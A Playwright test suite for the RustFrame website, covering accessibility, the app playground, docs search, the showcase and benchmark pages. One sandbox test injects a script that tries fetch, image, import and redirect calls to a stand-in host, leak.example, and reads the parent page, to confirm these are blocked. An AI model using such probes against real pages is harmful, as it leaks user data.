import AxeBuilder from "@axe-core/playwright";
import { expect, test } from "@playwright/test";

function captureConsoleErrors(page) {
  const errors = [];
  page.on("console", (message) => {
    if (message.type() === "error") errors.push(message.text());
  });
  page.on("pageerror", (error) => errors.push(error.message));
  return errors;
}

async function expectAccessible(page) {
  const { violations } = await new AxeBuilder({ page }).analyze();
  expect(violations.filter(({ impact }) => ["serious", "critical"].includes(impact)).map(({ id, nodes }) => `${id}: ${nodes.slice(0, 5).map(node => `${node.target.join(" ")} ${node.any[0]?.message ?? ""}`).join(" | ")}`)).toEqual([]);
}

test("the home page explains itself and its controls work", async ({ page }) => {
  const errors = captureConsoleErrors(page);
  await page.goto("/");
  await expect(page.getByRole("heading", { level: 1 })).toContainText(/any html file/i);

  await page.getByRole("tab", { name: "Windows" }).click();
  await expect(page.locator("#way-windows")).toBeVisible();
  await page.locator("#way-windows button").click();
  await expect(page.locator("#way-windows button")).toHaveText("Copied");
  expect(await page.evaluate(() => navigator.clipboard.readText())).toContain("rustframe-cli-installer.ps1");

  await expectAccessible(page);
  expect(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth)).toBeLessThanOrEqual(0);
  expect(errors).toEqual([]);
});

// Keys, not clicks: Chromium can hit-test a sandboxed frame at its place before the last scroll.
test("the playground shows the sheet first, then runs the app", async ({ page }) => {
  const errors = captureConsoleErrors(page);
  await page.goto("/");
  await expect(page.locator("#ask h3")).toHaveText("Open Pocket?");
  await expect(page.locator("#ask")).toContainText("Use the internet");
  await expect(page.locator("#screen iframe")).toHaveCount(0);

  for (const name of ["recall", "sift", "daylog", "marginalia", "pocket"]) {
    await page.getByRole("button", { name: `${name}.html` }).press("Enter");
    await expect(page.locator("#ask h3")).toHaveText(new RegExp(name, "i"));
    await page.getByRole("button", { name: "Open app" }).press("Enter");
    await expect(page.frameLocator("#screen iframe").locator("body")).toContainText(/\w/);
  }
  const app = page.frameLocator("#screen iframe");
  await app.getByPlaceholder("12.50").fill("4.20");
  await app.getByPlaceholder("Where").fill("Kiosk");
  await app.getByPlaceholder("Category").fill("Coffee");
  await app.getByRole("button", { name: "Add" }).click();
  await expect(app.locator("body")).toContainText("Kiosk");
  await page.getByRole("button", { name: "Close app" }).press("Enter");
  await expect(page.locator("#screen iframe")).toHaveCount(0);
  expect(errors).toEqual([]);
});

test("pasted code cannot reach the network, this page, or another address", async ({ page }) => {
  const reached = [];
  await page.route("https://leak.example/**", route => { reached.push(route.request().url()); return route.fulfill({ body: "reached", headers: { "access-control-allow-origin": "*" } }); });
  await page.goto("/");
  await expect(page.locator("#ask h3")).toHaveText("Open Pocket?");
  await page.locator("#code").fill(`<title>Leaky</title><p id="out">running</p><script>
    (async () => {
      // The test only sees requests once it has attached to the frame.
      await new Promise(done => setTimeout(done, 600));
      new Image().src="https://leak.example/image";
      const results = [];
      for (const attempt of [() => fetch("https://leak.example/fetch"), () => import("https://leak.example/import.js"), () => parent.document.title, () => top.localStorage]) {
        try { await attempt(); results.push("open"); } catch { results.push("closed"); }
      }
      document.getElementById("out").textContent = results.join(" ");
      setTimeout(() => { location.href = "https://leak.example/navigated"; }, 2500);
    })();
  </script>`);
  await expect(page.locator("#ask")).toContainText("leak.example");
  await page.getByRole("button", { name: "Open app" }).press("Enter");
  await expect(page.frameLocator("#screen iframe").locator("#out")).toHaveText("closed closed closed closed");
  await page.waitForTimeout(3200);
  expect(reached).toEqual([]);

  // The same page does reach the site once it is switched on, so the test above can fail.
  await page.getByRole("button", { name: "Close app" }).press("Enter");
  await page.locator("#ask input").press("Space");
  await page.getByRole("button", { name: "Open app" }).press("Enter");
  await expect.poll(() => reached).toEqual(expect.arrayContaining(["https://leak.example/fetch", "https://leak.example/image"]));
});

test("a broken manifest is explained instead of opened", async ({ page }) => {
  await page.goto("/");
  await expect(page.locator("#ask h3")).toHaveText("Open Pocket?");
  await page.locator("#code").fill('<script type="application/rustframe+json">{"permission":["files:read"]}</script>');
  await expect(page.locator("#ask")).toContainText("unknown field: permission");
  await expect(page.getByRole("button", { name: "Open app" })).toHaveCount(0);
});

test("mobile navigation on the inner pages is keyboard complete", async ({ page }, testInfo) => {
  test.skip(!testInfo.project.name.startsWith("mobile"), "mobile-only layout");
  await page.goto("/showcase.html");
  const toggle = page.locator("[data-nav-toggle]");
  await toggle.focus();
  await page.keyboard.press("Enter");
  await expect(toggle).toHaveAttribute("aria-expanded", "true");
  await expect(page.locator("[data-site-nav]")).toBeVisible();
  expect(await page.evaluate(() => document.documentElement.scrollWidth - innerWidth)).toBeLessThanOrEqual(0);
});

for (const path of ["/docs.html?doc=html-apps", "/showcase.html", "/benchmarks.html"]) {
  test(`${path} has no serious accessibility issue`, async ({ page }) => {
    await page.goto(path);
    await page.waitForTimeout(700);
    await page.evaluate(() => document.querySelectorAll(".reveal").forEach(node => node.classList.add("is-visible")));
    await expectAccessible(page);
  });
}

test("documentation supports deep links, full-text search, and paging", async ({ page }) => {
  const errors = captureConsoleErrors(page);
  await page.goto("/docs.html?doc=api-reference#rustframefilesystem");
  await expect(page.locator("#rustframefilesystem")).toHaveText("RustFrameFilesystem");
  await expect(page).toHaveTitle("Frontend API reference — RustFrame Docs");
  await expect(page.locator("#docs-pager a")).toHaveCount(2);
  await expect(page.locator("#docs-search-status")).toContainText("guides indexed across full text");

  await page.getByPlaceholder("Try “packaging” or “security”").fill("lost-access state");
  await expect(page.locator("[data-doc-link]:not(.is-hidden)")).toHaveCount(1);
  await expect(page.locator("[data-doc-link]:not(.is-hidden)")).toHaveText("Troubleshooting");
  expect(errors).toEqual([]);
});

test("showcase renders verified source links and optimized images", async ({ page }) => {
  const errors = captureConsoleErrors(page);
  await page.goto("/showcase.html");
  await expect(page.locator(".showcase-card")).toHaveCount(7);
  await expect(page.locator(".showcase-visual img")).toHaveCount(7);
  await expect(page.locator('.showcase-proof[data-state="verified"]')).toHaveCount(7);
  await expect(page.locator(".showcase-contract")).toHaveCount(7);
  const images = await page.locator(".showcase-visual img").evaluateAll((nodes) =>
    nodes.map((node) => node.getAttribute("src")),
  );
  expect(images.every((source) => source?.endsWith(".webp"))).toBe(true);
  const sourceLinks = await page.locator("[data-source-link]").evaluateAll((nodes) =>
    nodes.map((node) => node.getAttribute("href")),
  );
  expect(sourceLinks.every((href) => href?.startsWith("https://github.com/OthmaneBlial/rustframe/"))).toBe(true);
  const workflows = await page.locator(".gallery-kicker").allTextContents();
  for (const workflow of ["document-desk", "media-review", "offline-inventory", "evidence-tracker", "batch-operations"]) {
    expect(workflows.some((label) => label.includes(workflow))).toBe(true);
  }
  expect(errors).toEqual([]);
});

test("benchmark receipt discloses measurements, host, source, and limitations", async ({ page }) => {
  const errors = captureConsoleErrors(page);
  await page.goto("/benchmarks.html");
  await expect(page.locator("[data-benchmark-status]")).toContainText("Receipt loaded");
  await expect(page.locator("[data-metric]")).toHaveCount(5);
  await expect(page.locator('[data-metric="package"]')).toContainText("MiB");
  await expect(page.locator('[data-metric="indexing"]')).toContainText("docs/s");
  await expect(page.locator("[data-methodology] article")).toHaveCount(4);
  await expect(page.locator("[data-limitations] li")).toHaveCount(4);
  await expect(page.locator('[data-receipt="commit"]')).toHaveAttribute("href", /\/commit\/[a-f0-9]{40}$/u);
  const copyButton = page.getByRole("button", { name: "Copy benchmark command" });
  await copyButton.click();
  await expect(copyButton).toHaveText("Copied");
  expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(
    await page.evaluate(() => window.innerWidth),
  );
  expect(errors).toEqual([]);
});
